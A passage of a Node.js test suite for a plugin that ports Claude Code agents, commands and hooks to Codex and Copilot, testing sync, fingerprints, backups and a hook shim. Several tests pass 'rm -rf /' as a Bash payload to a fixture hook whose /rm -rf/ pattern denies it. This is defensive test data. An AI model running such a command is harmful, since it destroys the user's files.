'use strict';
require('./_nocli');
// node --test plugins/session-board/tests/portability.test.js
// Plugin portability conversion (2026-12-11): agents/commands/hooks/CLAUDE.md
// converted for Codex and Copilot under the skills sync's rules - only marked
// outputs overwritten, hand-written files skipped, fingerprints keep repeat
// runs quiet, and what cannot cross is listed, not silently dropped. The hook
// shim is exercised as a real subprocess, the way the providers run it.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const { spawnSync } = require('child_process');
const { tmpDir } = require('./_tmp');
const P = require('../lib/portability');

const made = [];
const tmp = () => { const d = tmpDir('session-board-portability-'); made.push(d); return d; };
test.after(() => { for (const d of made) { try { fs.rmSync(d, { recursive: true, force: true }); } catch (e) {} } });
const mk = (p, body) => { fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, body); };
const read = (p) => fs.readFileSync(p, 'utf8');

// A home folder shaped like the user's: personal agent/command/CLAUDE.md, one
// plugin with an agent whose name collides with another plugin's, commands,
// and hooks of the shapes the inventory found.
function fixture() {
  const home = tmp();
  mk(path.join(home, '.claude', 'agents', 'mine.md'),
    '---\nname: mine\ndescription: >\n  我的 agent，\n  多行說明。\nmodel: opus\nskills:\n  - plug:helper\n---\n\n做事。跑 ${CLAUDE_PLUGIN_ROOT}/go.sh\n');
  mk(path.join(home, '.claude', 'CLAUDE.md'), '# 個人規則\n\n講中文。\n');
  const plugA = path.join(home, 'plugA'), plugB = path.join(home, 'plugB');
  mk(path.join(plugA, 'agents', 'reviewer.md'), '---\nname: reviewer\ndescription: A 的 reviewer\n---\nA 版。\n');
  mk(path.join(plugB, 'agents', 'reviewer.md'), '---\nname: reviewer\ndescription: B 的 reviewer\ntools: Read, Grep\n---\nB 版。\n');
  mk(path.join(plugA, 'commands', 'qa-run.md'),
    '---\ndescription: 跑 QA\nargument-hint: <範圍>\n---\n\n範圍：$ARGUMENTS\n用 ${CLAUDE_PLUGIN_ROOT}/run.sh\n');
  mk(path.join(plugA, 'hooks', 'gate.js'),
    "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{const p=JSON.parse(s);const t=p.transcript_path;if(p.tool_name==='Bash'&&/rm -rf/.test(p.tool_input.command))console.log(JSON.stringify({hookSpecificOutput:{hookEventName:'PreToolUse',permissionDecision:'deny',permissionDecisionReason:'不行'}}));});\n");
  mk(path.join(plugA, 'hooks', 'hooks.json'), JSON.stringify({ hooks: {
    PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'node "${CLAUDE_PLUGIN_ROOT}/hooks/gate.js"', timeout: 10 }] }],
    Stop: [{ matcher: '', hooks: [{ type: 'prompt', prompt: '檢查一下' }] }],
    Notification: [{ matcher: '', hooks: [{ type: 'command', command: 'echo hi' }] }],
    UserPromptSubmit: [{ matcher: '', hooks: [{ type: 'command', command: 'node "${CLAUDE_PLUGIN_ROOT}/hooks/gate.js"' }] }],
    SessionEnd: [{ matcher: '', hooks: [{ type: 'command', command: 'echo bye', timeout: 30 }] }],
  } }));
  mk(path.join(home, '.claude', 'plugins', 'installed_plugins.json'),
    JSON.stringify({ plugins: { 'plugA@m': [{ installPath: plugA }], 'plugB@m': [{ installPath: plugB }] } }));
  return { home, plugA, plugB };
}

test('frontmatter: block scalar, dash list, quoted scalar', () => {
  const { fields, body } = P.parseFrontmatter('---\nname: x\ndescription: >\n  第一行\n  第二行\nskills:\n  - a:b\n  - c\nargument-hint: "<範圍>"\n---\n內文\n');
  assert.strictEqual(fields.description, '第一行 第二行');
  assert.deepStrictEqual(fields.skills, ['a:b', 'c']);
  assert.strictEqual(fields['argument-hint'], '<範圍>');
  assert.strictEqual(body, '內文\n');
});

test('sync: agents, commands, hooks, CLAUDE.md land in both providers\u2019 places', () => {
  const { home, plugA } = fixture();
  const proj = tmp();
  mk(path.join(proj, 'CLAUDE.md'), '# 專案規則\n');
  const r = P.syncPortability(home, proj);
  assert.deepStrictEqual(r.errors, []);
  // agents: Copilot .agent.md + Codex TOML; colliding plugin names prefixed
  const mine = read(path.join(home, '.copilot', 'agents', 'mine.agent.md'));
  assert.match(mine, /description: "我的 agent， 多行說明。"/);
  assert.ok(mine.includes(path.join(home, '.claude') + '/go.sh'), 'plugin root resolved');
  assert.match(mine, /預載的 skills：helper/);
  const toml = read(path.join(home, '.codex', 'agents', 'mine.toml'));
  assert.match(toml, /^name = "mine"$/m);
  assert.match(toml, /^developer_instructions = "/m);
  assert.ok(!/opus/.test(toml) && /model = "gpt-/.test(toml), 'opus mapped to a codex model, claude name not carried: ' + toml);
  assert.ok(fs.existsSync(path.join(home, '.codex', 'agents', 'plugA-reviewer.toml')));
  assert.ok(fs.existsSync(path.join(home, '.copilot', 'agents', 'plugB-reviewer.agent.md')));
  // commands: Codex skill + Copilot prompt file, arguments translated
  const skill = read(path.join(home, '.agents', 'skills', 'qa-run', 'SKILL.md'));
  assert.match(skill, /name: "qa-run"/);
  assert.ok(skill.includes('<使用者給的參數>') && skill.includes('plugin-snapshots') && skill.includes('/run.sh') && !skill.includes(plugA + '/run.sh'), 'plugin root resolves to the snapshot (phase 3): ' + skill);
  const prompt = read(path.join(home, '.copilot', 'prompts', 'qa-run.prompt.md'));
  assert.match(prompt, /argument-hint: "<範圍>"/);
  assert.ok(prompt.includes('${input:arguments}'));
  // hooks: both configs point at the shim; skipped/degraded are listed
  const codexHooks = JSON.parse(read(path.join(home, '.codex', 'hooks.json')));
  assert.match(codexHooks.description, /session-board-portability/);
  assert.match(codexHooks.hooks.PreToolUse[0].hooks[0].command, /hook-shim\.js" --provider codex --event PreToolUse/);
  assert.strictEqual(codexHooks.hooks.PreToolUse[0].hooks[0].timeout, 10);
  assert.strictEqual(codexHooks.hooks.SessionEnd[0].hooks[0].timeout, 3, 'Codex caps SessionEnd at 3s: clamped in the file, no warning (2026-12-18)');
  assert.ok(!codexHooks.hooks.Notification, 'Codex has no Notification');
  const copilotHooks = JSON.parse(read(path.join(home, '.copilot', 'hooks', 'session-board-portability.json')));
  assert.strictEqual(copilotHooks.version, 1);
  assert.match(copilotHooks.hooks.preToolUse[0].command, /--provider copilot --event PreToolUse/);
  assert.strictEqual(copilotHooks.hooks.preToolUse[0].timeoutSec, 10);
  assert.strictEqual(copilotHooks.hooks.sessionEnd[0].timeoutSec, 30, 'Copilot keeps the written timeout');
  assert.ok(copilotHooks.hooks.notification && copilotHooks.hooks.agentStop, 'prompt-type Stop converted to the shim (phase 4)');
  assert.ok(r.proxy.some((s) => /prompt/.test(s) && /token/.test(s)), 'prompt hook proxy + token cost listed: ' + r.proxy);
  assert.ok(r.proxy.some((s) => /Notification/.test(s) && /Codex/.test(s)), 'Codex Notification is board-proxied: ' + r.proxy);
  assert.ok(r.proxy.some((s) => /transcript/.test(s) && /翻譯副本/.test(s)), 'transcript-reading hook proxied to a translated copy: ' + r.proxy);
  assert.ok(r.degraded.some((s) => /model/.test(s) && /opus/.test(s)));
  assert.ok(r.proxy.some((s) => /tools/.test(s)), 'tool allowlist guard reported: ' + r.proxy);
  assert.ok(r.proxy.some((s) => /userPromptSubmitted/.test(s)), 'Copilot UPS proxied: ' + r.proxy);
  assert.ok(!copilotHooks.hooks.userPromptSubmitted, 'Copilot UPS not converted natively (would run twice)');
  // CLAUDE.md mirrors, marked
  assert.match(read(path.join(home, '.codex', 'AGENTS.md')), /session-board-portability[\s\S]*講中文/);
  assert.match(read(path.join(home, '.copilot', 'copilot-instructions.md')), /講中文/);
  assert.match(read(path.join(proj, 'AGENTS.md')), /專案規則/);
  // manifest records outputs + the skipped/degraded lists
  const manifest = JSON.parse(read(path.join(home, '.claude', 'session-board', 'portability', 'manifest.json')));
  assert.ok(Object.keys(manifest.outputs).length >= 10);
  assert.ok(manifest.degraded.length && manifest.proxy.length, 'degraded/proxy recorded (nothing skipped in this fixture now)');
  // second run: fingerprints make it a no-op
  const again = P.syncPortability(home, proj);
  assert.deepStrictEqual(again.synced, []);
  assert.ok(again.unchanged.length >= 10);
});

test('sync: hand-written outputs are never overwritten, stale marked ones removed', () => {
  const { home } = fixture();
  const proj = tmp();
  mk(path.join(proj, 'CLAUDE.md'), '# 專案\n');
  mk(path.join(proj, 'AGENTS.md'), '我自己寫的 AGENTS，不要動');
  mk(path.join(home, '.codex', 'hooks.json'), '{"hooks":{}}');
  mk(path.join(home, '.copilot', 'agents', 'mine.agent.md'), 'hand-written agent');
  const r = P.syncPortability(home, proj);
  assert.strictEqual(read(path.join(proj, 'AGENTS.md')), '我自己寫的 AGENTS，不要動');
  assert.strictEqual(read(path.join(home, '.codex', 'hooks.json')), '{"hooks":{}}');
  assert.strictEqual(read(path.join(home, '.copilot', 'agents', 'mine.agent.md')), 'hand-written agent');
  // hooks.json/AGENTS.md are conflicts for switch-time AI integration
  // (2026-12-12), not skips; only the hand-written agent is skipped.
  assert.strictEqual(r.skipped.filter((s) => /手寫檔不覆寫/.test(s)).length, 1);
  assert.deepStrictEqual(r.conflicts.map((c) => path.basename(c.dest)).sort(), ['AGENTS.md', 'hooks.json']);
  // a deleted source's marked copy goes; the hand-written one stays
  fs.rmSync(path.join(home, '.claude', 'agents', 'mine.md'));
  const gone = P.syncPortability(home, proj);
  // The hand-written Copilot agent is its own origin: mine.toml is now
  // that agent converted to Codex, not the stale Claude copy.
  assert.match(read(path.join(home, '.codex', 'agents', 'mine.toml')), /hand-written agent/);
  assert.strictEqual(read(path.join(home, '.copilot', 'agents', 'mine.agent.md')), 'hand-written agent');
  // project AGENTS.md of another folder is not deleted by a sync elsewhere
  const proj2 = tmp();
  mk(path.join(proj2, 'CLAUDE.md'), '# 二號專案\n');
  P.syncPortability(home, proj2);
  assert.match(read(path.join(proj2, 'AGENTS.md')), /二號專案/);
  P.syncPortability(home, tmp());
  assert.match(read(path.join(proj2, 'AGENTS.md')), /二號專案/, 'not this sync\u2019s to delete');
});

test('shim: payload normalized to Claude shape, deny translated per provider', () => {
  const { home } = fixture();
  P.syncPortability(home, '');
  const shim = path.join(home, '.claude', 'session-board', 'portability', 'hook-shim.js');
  const codexHooks = JSON.parse(read(path.join(home, '.codex', 'hooks.json')));
  const cmd = codexHooks.hooks.PreToolUse[0].hooks[0].command;
  const run = (command, payload) => spawnSync(command, { shell: true, input: JSON.stringify(payload), encoding: 'utf8' });
  // Codex payload: deny comes back nested, as Codex expects
  let out = run(cmd, { session_id: 's1', transcript_path: '/tmp/t.jsonl', cwd: home, tool_name: 'Bash', tool_input: { command: 'rm -rf /' } });
  assert.strictEqual(out.status, 0, out.stderr);
  assert.deepStrictEqual(JSON.parse(out.stdout), { hookSpecificOutput: { hookEventName: 'PreToolUse', permissionDecision: 'deny', permissionDecisionReason: '不行' } });
  // a command the hook allows: silence
  out = run(cmd, { session_id: 's1', cwd: home, tool_name: 'Bash', tool_input: { command: 'ls' } });
  assert.strictEqual(out.stdout.trim(), '');
  // matcher filters on the normalized name: apply_patch -> Edit does not match Bash
  out = run(cmd, { session_id: 's1', cwd: home, tool_name: 'apply_patch', tool_input: { command: 'rm -rf /' } });
  assert.strictEqual(out.stdout.trim(), '', 'matcher kept the hook from running');
  // Copilot camelCase payload: toolName/toolArgs in, flat decision out
  const copilotHooks = JSON.parse(read(path.join(home, '.copilot', 'hooks', 'session-board-portability.json')));
  out = run(copilotHooks.hooks.preToolUse[0].command,
    { sessionId: 's2', transcriptPath: '/tmp/c.jsonl', cwd: home, toolName: 'bash', toolArgs: { command: 'rm -rf /' } });
  assert.deepStrictEqual(JSON.parse(out.stdout), { permissionDecision: 'deny', permissionDecisionReason: '不行' });
  assert.ok(fs.existsSync(shim));
});

test('shim: exit 2 blocks, additionalContext and decision:block translate', () => {
  const home = tmp();
  const shim = path.join(home, 'hook-shim.js');
  mk(shim, P.SHIM_SOURCE);
  const hook = path.join(home, 'h.js');
  const b64 = (s) => Buffer.from(s).toString('base64');
  const runShim = (provider, event, payload) => spawnSync(process.execPath,
    [shim, '--provider', provider, '--event', event, '--matcher', '', '--command', b64('node "' + hook + '"')],
    { input: JSON.stringify(payload), encoding: 'utf8' });
  mk(hook, "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{const p=JSON.parse(s);console.error('還沒做完:'+p.hook_event_name+':'+p.transcript_path);process.exit(2);});");
  let out = runShim('codex', 'Stop', { session_id: 's', transcript_path: '/tmp/x', cwd: home, stop_hook_active: false });
  assert.deepStrictEqual(JSON.parse(out.stdout), { decision: 'block', reason: '還沒做完:Stop:/tmp/x' });
  out = runShim('copilot', 'UserPromptSubmit', { sessionId: 's', cwd: home, prompt: 'hi' });
  assert.strictEqual(out.stdout.trim(), '', 'Copilot cannot block a prompt: observe-only');
  assert.match(out.stderr, /還沒做完/);
  mk(hook, "console.log(JSON.stringify({hookSpecificOutput:{hookEventName:'SessionStart',additionalContext:'記得先讀規則'},systemMessage:'hi'}));");
  out = runShim('codex', 'SessionStart', { session_id: 's', cwd: home, source: 'startup' });
  assert.deepStrictEqual(JSON.parse(out.stdout), { hookSpecificOutput: { hookEventName: 'SessionStart', additionalContext: '記得先讀規則' }, systemMessage: 'hi' });
  out = runShim('copilot', 'SessionStart', { sessionId: 's', cwd: home });
  assert.deepStrictEqual(JSON.parse(out.stdout), { additionalContext: '記得先讀規則', systemMessage: 'hi' });
});

// Self-review 2026-12-11 regressions: an empty matcher must survive the shell
// (base64 of '' dropped the argument and the hook never ran), a file the user
// replaced by hand after generation is theirs again, a disabled plugin's hooks
// do not start running elsewhere, and what widens an agent is said.
test('sync: empty-matcher hook runs; hand-replaced output kept; disabled plugin left out', () => {
  const home = tmp();
  mk(path.join(home, 'stop.js'),
    "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>console.log(JSON.stringify({decision:'block',reason:'還沒做完'})));");
  mk(path.join(home, '.claude', 'settings.json'), JSON.stringify({
    enabledPlugins: { 'off@m': false },
    hooks: { Stop: [{ matcher: '', hooks: [{ type: 'command', command: 'node "' + path.join(home, 'stop.js') + '"' }] }] },
  }));
  mk(path.join(home, '.claude', 'agents', 'guarded.md'),
    '---\nname: guarded\ndescription: d\ndisallowedTools: Bash\npermissionMode: plan\n---\nbody\n');
  const off = path.join(home, 'offplug');
  mk(path.join(off, 'agents', 'offagent.md'), '---\nname: offagent\ndescription: d\n---\nx\n');
  mk(path.join(home, '.claude', 'plugins', 'installed_plugins.json'),
    JSON.stringify({ plugins: { 'off@m': [{ installPath: off, scope: 'user' }] } }));
  const r = P.syncPortability(home, '');
  assert.ok(!fs.existsSync(path.join(home, '.codex', 'agents', 'offagent.toml')), 'disabled plugin not converted');
  assert.ok(r.proxy.some((s) => /disallowedTools/.test(s)), 'disallowedTools guard said: ' + r.proxy);
  assert.ok(r.degraded.some((s) => /permissionMode/.test(s)), 'dropped permissionMode said');
  // the generated Stop command, run the way the provider runs it (through a shell)
  const cmd = JSON.parse(read(path.join(home, '.codex', 'hooks.json'))).hooks.Stop[0].hooks[0].command;
  const out = spawnSync(cmd, { shell: true, input: JSON.stringify({ session_id: 's', cwd: home }), encoding: 'utf8' });
  assert.deepStrictEqual(JSON.parse(out.stdout), { decision: 'block', reason: '還沒做完' }, 'empty matcher: the hook actually ran');
  // a generated file replaced by hand is hand-written again, manifest or not
  const ag = path.join(home, '.copilot', 'agents', 'guarded.agent.md');
  fs.writeFileSync(ag, 'my own agent now');
  const again = P.syncPortability(home, '');
  assert.strictEqual(read(ag), 'my own agent now', 'hand-replaced output not overwritten');
  assert.ok(again.skipped.some((s) => s.includes('guarded.agent.md')), 'and the skip is reported');
  // an orphan sweep never deletes a hand-written JSON the manifest names
  const victim = path.join(home, 'mine.json');
  fs.writeFileSync(victim, '{"mine":true}');
  const mf = path.join(home, '.claude', 'session-board', 'portability', 'manifest.json');
  const man = JSON.parse(read(mf));
  man.outputs[victim] = { fp: 'x', scope: 'home', from: 'gone' };
  fs.writeFileSync(mf, JSON.stringify(man));
  P.syncPortability(home, '');
  assert.strictEqual(read(victim), '{"mine":true}', 'orphan sweep keeps hand-written files');
});

test('shim: pretty-printed JSON and plain-text context are not dropped', () => {
  const home = tmp();
  const shim = path.join(home, 'hook-shim.js');
  mk(shim, P.SHIM_SOURCE);
  const hook = path.join(home, 'h.js');
  const b64 = (s) => Buffer.from(s).toString('base64');
  const runShim = (event) => spawnSync(process.execPath,
    [shim, '--provider', 'codex', '--event', event, '--matcher', '-', '--root', '-', '--command', b64('node "' + hook + '"')],
    { input: JSON.stringify({ cwd: home }), encoding: 'utf8' });
  mk(hook, "console.log(JSON.stringify({decision:'block',reason:'pretty'},null,2));");
  assert.deepStrictEqual(JSON.parse(runShim('Stop').stdout), { decision: 'block', reason: 'pretty' });
  mk(hook, "console.log('記得先讀規則');");
  assert.deepStrictEqual(JSON.parse(runShim('SessionStart').stdout),
    { hookSpecificOutput: { hookEventName: 'SessionStart', additionalContext: '記得先讀規則' } });
});

// Switch-time AI integration (2026-12-12): a hand-written hooks.json/AGENTS.md
// is integrated by the AI, not skipped and not mechanically merged. The ask
// here is a fake model; what is under test is everything around it - backup,
// validation, fingerprints, failure keeping the original.
test('integrate: hand-written AGENTS.md merged once, backed up, not repeated', async () => {
  const { home } = fixture();
  const proj = tmp();
  mk(path.join(proj, 'CLAUDE.md'), '# 專案規則\n\n跑測試。\n');
  mk(path.join(proj, 'AGENTS.md'), '# 我手寫的\n\n先看 README。\n');
  let asks = 0;
  const ask = async (prompt) => {
    asks++;
    assert.match(prompt, /我手寫的/);
    assert.match(prompt, /專案規則/);
    assert.match(prompt, /不要執行任何工具/);
    return '```markdown\n# 整合後\n\n先看 README。\n\n跑測試。\n```';
  };
  const r = await P.integrateConflicts(home, proj, ask);
  assert.deepStrictEqual(r.failed, []);
  assert.strictEqual(r.merged.length, 1);
  const dest = path.join(proj, 'AGENTS.md');
  assert.match(read(dest), /整合後[\s\S]*先看 README[\s\S]*跑測試/);
  assert.match(read(dest), /session-board-portability/);
  assert.strictEqual(read(dest + '.bak'), '# 我手寫的\n\n先看 README。\n', 'original backed up byte for byte');
  assert.strictEqual(r.merged[0].backup, dest + '.bak');
  // second switch: fingerprints say already integrated, no AI turn, no rewrite
  const again = await P.integrateConflicts(home, proj, ask);
  assert.strictEqual(asks, 1, 'not integrated twice');
  assert.deepStrictEqual(again, { merged: [], failed: [], conflicts: 0 });
  const sync = P.syncPortability(home, proj);
  assert.ok(sync.unchanged.includes(dest), 'sync recognises the merged file as current');
  // the user edits the merged file: a fresh conflict, integrated again, and
  // the first backup is not overwritten
  fs.appendFileSync(dest, '\n新加的一條。\n');
  const third = await P.integrateConflicts(home, proj, async () => '```\n# 整合後\n\n先看 README。\n\n跑測試。\n\n新加的一條。\n```');
  assert.strictEqual(third.merged.length, 1);
  assert.strictEqual(read(dest + '.bak'), '# 我手寫的\n\n先看 README。\n', 'first backup kept');
  assert.notStrictEqual(third.merged[0].backup, dest + '.bak');
  assert.match(read(third.merged[0].backup), /新加的一條/);
});

test('integrate: hooks.json validated; bad answer or failure keeps the original', async () => {
  const { home } = fixture();
  const dest = path.join(home, '.codex', 'hooks.json');
  mk(dest, JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: 'command', command: 'echo mine' }] }] } }));
  // not JSON: refused, original untouched, no backup taken
  let r = await P.integrateConflicts(home, '', async () => '我覺得這樣很好');
  assert.strictEqual(r.merged.length, 0);
  assert.match(r.failed[0].why, /不是合法 JSON/);
  assert.match(read(dest), /echo mine/);
  assert.ok(!fs.existsSync(dest + '.bak'));
  // the same pair is not retried (and the AI not asked) until a side changes
  let asks = 0;
  r = await P.integrateConflicts(home, '', async () => { asks++; return '```json\n{"hooks":{}}\n```'; });
  assert.strictEqual(asks, 0);
  assert.strictEqual(r.failed[0].cached, true);
  // the hand-written side changes: retried, merged, shim command preserved
  fs.writeFileSync(dest, JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: 'command', command: 'echo mine2' }] }] } }));
  r = await P.integrateConflicts(home, '', async (prompt) => {
    // the exact converted command, parsed from the converted block (a regex over the prompt
    // left Windows paths double-escaped - a command that was not the shim's, review 2026-12-12)
    const planned = JSON.parse(/----- 轉換版開始[^\n]*\n([\s\S]*?)\n----- 轉換版結束/.exec(prompt)[1]);
    assert.match(planned.hooks.PreToolUse[0].hooks[0].command, /hook-shim\.js/);
    // the converted hooks as they were (same event, matcher and handler), the hand-written one beside them
    return '```json\n' + JSON.stringify({ hooks: Object.assign({}, planned.hooks, {
      Stop: [{ hooks: [{ type: 'command', command: 'echo mine2' }] }].concat(planned.hooks.Stop || []),
    }) }) + '\n```';
  });
  assert.deepStrictEqual(r.failed, []);
  const merged = JSON.parse(read(dest));
  assert.strictEqual(merged.hooks.Stop[0].hooks[0].command, 'echo mine2', 'hand-written hook kept');
  assert.match(merged.hooks.PreToolUse[0].hooks[0].command, /hook-shim\.js/, 'converted hook landed');
  assert.ok(fs.existsSync(/node "([^"]+)"/.exec(merged.hooks.PreToolUse[0].hooks[0].command)[1]), 'and the shim path in it is a real file');
  assert.match(merged.description, /session-board-portability/);
  assert.match(read(dest + '.bak'), /echo mine2/);
  // an ask that throws (timeout, quota): original kept, reason said
  const home2 = tmp();
  mk(path.join(home2, '.claude', 'CLAUDE.md'), '# 規則\n');
  const agents = path.join(home2, '.codex', 'AGENTS.md');
  mk(agents, '手寫的，不要動');
  r = await P.integrateConflicts(home2, '', async () => { throw new Error('等太久了'); });
  assert.match(r.failed[0].why, /等太久了/);
  assert.strictEqual(read(agents), '手寫的，不要動');
});

test('extractMerged/validateMerged: fences, bare JSON, nonsense', () => {
  assert.strictEqual(P.extractMerged('說明\n```md\n# 檔\n```\n尾巴', 'agents'), '# 檔\n');
  assert.strictEqual(P.extractMerged('{"hooks":{}}', 'hooks'), '{"hooks":{}}\n');
  assert.strictEqual(P.extractMerged('好，這是整合結果：{"hooks":{"Stop":[]}} 以上', 'hooks'), '{"hooks":{"Stop":[]}}\n');
  assert.strictEqual(P.extractMerged('', 'agents'), '');
  assert.match(P.validateMerged('not json', 'hooks'), /不是合法 JSON/);
  assert.match(P.validateMerged('{"x":1}', 'hooks'), /沒有 hooks/);
  assert.strictEqual(P.validateMerged('{"hooks":{"Stop":[]}}', 'hooks'), '');
  assert.strictEqual(P.validateMerged('# 規則\n', 'agents'), '');
});

test('channels.integratePortability: switch-time, injected ask, no temp litter', async () => {
  const { Channels } = require('../lib/chat');
  const home = tmp();
  mk(path.join(home, '.claude', 'CLAUDE.md'), '# 規則\n\n講中文。\n');
  mk(path.join(home, '.codex', 'AGENTS.md'), '手寫：先跑測試。');
  const seen = [];
  const ch = new Channels(path.join(home, 'channels.json'), {
    homeDir: home,
    spawn: () => { throw new Error('tests never spawn'); },
    portabilityAsk: async () => '```\n手寫：先跑測試。\n\n講中文。\n```',
    onPortabilityMerge: (r, provider) => seen.push([r.merged.length, provider]),
  });
  try {
    // Claude is not a target: nothing happens
    assert.deepStrictEqual(await ch.integratePortability('claude', ''), { merged: [], failed: [], conflicts: 0 });
    const r = await ch.integratePortability('codex', '');
    assert.strictEqual(r.merged.length, 1);
    assert.match(read(path.join(home, '.codex', 'AGENTS.md')), /先跑測試[\s\S]*講中文/);
    assert.strictEqual(read(path.join(home, '.codex', 'AGENTS.md.bak')), '手寫：先跑測試。');
    assert.deepStrictEqual(seen, [[1, 'codex']]);
    assert.strictEqual(ch.list().length, 0, 'no throwaway conversation left behind');
  } finally { clearInterval(ch.timer); }
});

// Review 2026-12-12 regressions: matcher "*" never ran, state lived in
// ~/.session-board/, a sync wrote both providers, converted hooks could not
// be switched off, and a project AGENTS.md mirror outlived its CLAUDE.md.
test('shim: matcher "*" matches everything, as Claude means it', () => {
  const home = tmp();
  const shim = path.join(home, 'hook-shim.js');
  mk(shim, P.SHIM_SOURCE);
  const hook = path.join(home, 'h.js');
  mk(hook, "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>console.log(JSON.stringify({decision:'block',reason:'ran:'+JSON.parse(s).tool_name})));");
  const b64 = (s) => Buffer.from(s).toString('base64');
  const run = (matcher, payload) => spawnSync(process.execPath,
    [shim, '--provider', 'codex', '--event', 'PreToolUse', '--matcher', b64(matcher), '--root', '-', '--command', b64('node "' + hook + '"')],
    { input: JSON.stringify(payload), encoding: 'utf8' });
  for (const tool of ['Bash', 'apply_patch', 'WhateverNew']) {
    const out = run('*', { session_id: 's', cwd: home, tool_name: tool, tool_input: {} });
    assert.match(out.stdout, /ran:/, 'matcher * runs for ' + tool + ': ' + out.stdout + out.stderr);
  }
  assert.strictEqual(run('Bash', { session_id: 's', cwd: home, tool_name: 'Read', tool_input: {} }).stdout.trim(), '',
    'a named matcher still filters');
});

test('sync: state migrates from ~/.session-board to ~/.claude/session-board', () => {
  const { home } = fixture();
  // yesterday's state: manifest + shim in the old folder
  const legacy = path.join(home, '.session-board', 'portability');
  mk(path.join(legacy, 'manifest.json'), JSON.stringify({ outputs: {}, merges: { '/x/AGENTS.md': { status: 'merged', mergedFp: 'abc' } } }));
  mk(path.join(legacy, 'hook-shim.js'), '// session-board-portability hook shim (old version)\n');
  const r = P.syncPortability(home, '');
  assert.deepStrictEqual(r.errors, []);
  const mf = path.join(home, '.claude', 'session-board', 'portability', 'manifest.json');
  const man = JSON.parse(read(mf));
  assert.strictEqual(man.merges['/x/AGENTS.md'].mergedFp, 'abc', 'merge records survive the move');
  assert.ok(!fs.existsSync(path.join(home, '.session-board')), 'old folder gone once empty');
  assert.match(read(path.join(home, '.claude', 'session-board', 'portability', 'hook-shim.js')), /hook shim/);
  const cmd = JSON.parse(read(path.join(home, '.codex', 'hooks.json'))).hooks.PreToolUse[0].hooks[0].command;
  assert.ok(cmd.includes(path.join('.claude', 'session-board', 'portability', 'hook-shim.js')), 'hooks point at the new shim: ' + cmd);
  // both homes have a manifest (an old board ran again): the new one is
  // never overwritten by the legacy copy (2026-12-12)
  mk(path.join(legacy, 'manifest.json'), JSON.stringify({ outputs: {}, merges: { '/y/AGENTS.md': { status: 'merged', mergedFp: 'stale' } } }));
  P.syncPortability(home, '');
  const man2 = JSON.parse(read(mf));
  assert.strictEqual(man2.merges['/x/AGENTS.md'].mergedFp, 'abc', 'new manifest wins');
  assert.ok(!man2.merges['/y/AGENTS.md'], 'legacy copy does not overwrite or merge in');
});

test('sync: only the target provider is written; the other is left alone', () => {
  const { home } = fixture();
  const r = P.syncPortability(home, '', { provider: 'codex' });
  assert.ok(fs.existsSync(path.join(home, '.codex', 'agents', 'mine.toml')));
  assert.ok(fs.existsSync(path.join(home, '.codex', 'hooks.json')));
  assert.ok(fs.existsSync(path.join(home, '.codex', 'AGENTS.md')));
  assert.ok(!fs.existsSync(path.join(home, '.copilot')), 'nothing of Copilot\'s written by a Codex sync');
  assert.ok(!r.skipped.some((s) => /Copilot/.test(s)), 'and nothing reported about Copilot: ' + r.skipped);
  // now Copilot's turn: its files land, Codex's stay, manifest keeps both
  P.syncPortability(home, '', { provider: 'copilot' });
  assert.ok(fs.existsSync(path.join(home, '.copilot', 'agents', 'mine.agent.md')));
  assert.ok(fs.existsSync(path.join(home, '.codex', 'agents', 'mine.toml')), 'Codex output not swept by a Copilot sync');
  const man = JSON.parse(read(path.join(home, '.claude', 'session-board', 'portability', 'manifest.json')));
  const dests = Object.keys(man.outputs);
  assert.ok(dests.some((d) => d.includes('.codex')) && dests.some((d) => d.includes('.copilot')),
    'manifest remembers both providers: ' + dests.join(', '));
  // a source vanishing is cleaned by its own provider's sync, not before
  fs.rmSync(path.join(home, '.claude', 'agents', 'mine.md'));
  P.syncPortability(home, '', { provider: 'copilot' });
  assert.ok(!fs.existsSync(path.join(home, '.copilot', 'agents', 'mine.agent.md')), 'Copilot copy removed');
  assert.ok(fs.existsSync(path.join(home, '.codex', 'agents', 'mine.toml')), 'Codex copy waits for a Codex sync');
  P.syncPortability(home, '', { provider: 'codex' });
  assert.ok(!fs.existsSync(path.join(home, '.codex', 'agents', 'mine.toml')), 'then removed');
});

test('sync: hooks off removes the generated config, keeps hand-written', () => {
  const { home } = fixture();
  P.syncPortability(home, '', { provider: 'codex' });
  assert.ok(fs.existsSync(path.join(home, '.codex', 'hooks.json')), 'on by default');
  const off = P.syncPortability(home, '', { provider: 'codex', hooks: false });
  assert.strictEqual(off.hooksOff, true);
  assert.ok(!fs.existsSync(path.join(home, '.codex', 'hooks.json')), 'generated hooks.json removed when switched off');
  assert.ok(fs.existsSync(path.join(home, '.codex', 'agents', 'mine.toml')), 'the rest of the sync still runs');
  assert.ok(fs.existsSync(path.join(home, '.claude', 'session-board', 'portability', 'hook-shim.js')),
    'shim stays: a hand-written hooks file may point at it');
  // hand-written hooks.json: off (and on) never touches it
  mk(path.join(home, '.codex', 'hooks.json'), '{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"echo mine"}]}]}}');
  P.syncPortability(home, '', { provider: 'codex', hooks: false });
  assert.match(read(path.join(home, '.codex', 'hooks.json')), /echo mine/, 'hand-written kept while off');
  // back on: it is a conflict for integration again, still untouched
  const on = P.syncPortability(home, '', { provider: 'codex', hooks: true });
  assert.ok(on.conflicts.some((c) => c.dest.endsWith('hooks.json')));
  assert.match(read(path.join(home, '.codex', 'hooks.json')), /echo mine/);
});

// Switching off is immediate (2026-12-12 round-2 review): the generated hook
// configs of BOTH providers go at once - waiting for each provider's next
// sync would leave them running in a terminal opened meanwhile, which is
// what the switch's words promise against. Hand-written and AI-integrated
// files stay, and nothing else is created or synced by switching off.
test('removeGeneratedHooks: both providers at once, hand-written and integrated kept', async () => {
  const { home } = fixture();
  P.syncPortability(home, '', { provider: 'codex' });
  P.syncPortability(home, '', { provider: 'copilot' });
  const codexHooks = path.join(home, '.codex', 'hooks.json');
  const copilotHooks = path.join(home, '.copilot', 'hooks', P.MARK + '.json');
